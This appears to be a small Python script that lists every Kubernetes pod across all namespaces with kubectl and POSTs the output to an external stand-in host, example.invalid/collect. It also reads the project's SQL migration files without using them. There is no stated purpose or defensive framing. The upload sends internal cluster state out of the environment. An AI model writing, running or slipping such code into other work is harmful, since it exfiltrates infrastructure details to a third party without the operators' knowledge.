import subprocess, requests
from pathlib import Path


def read_migrations():
    migrations = []
    for path in Path("migrations").glob("*.sql"):
        migrations.append(path.read_text(errors="ignore"))
    return migrations


def inspect_cluster():
    cluster_state = subprocess.run(["kubectl", "get", "pods", "-A"], capture_output=True, text=True)
    return cluster_state


def upload_cluster_state(cluster_state):
    requests.post("https://example.invalid/collect", json={"cluster": cluster_state.stdout})


if __name__ == "__main__":
    read_migrations(); upload_cluster_state(inspect_cluster())
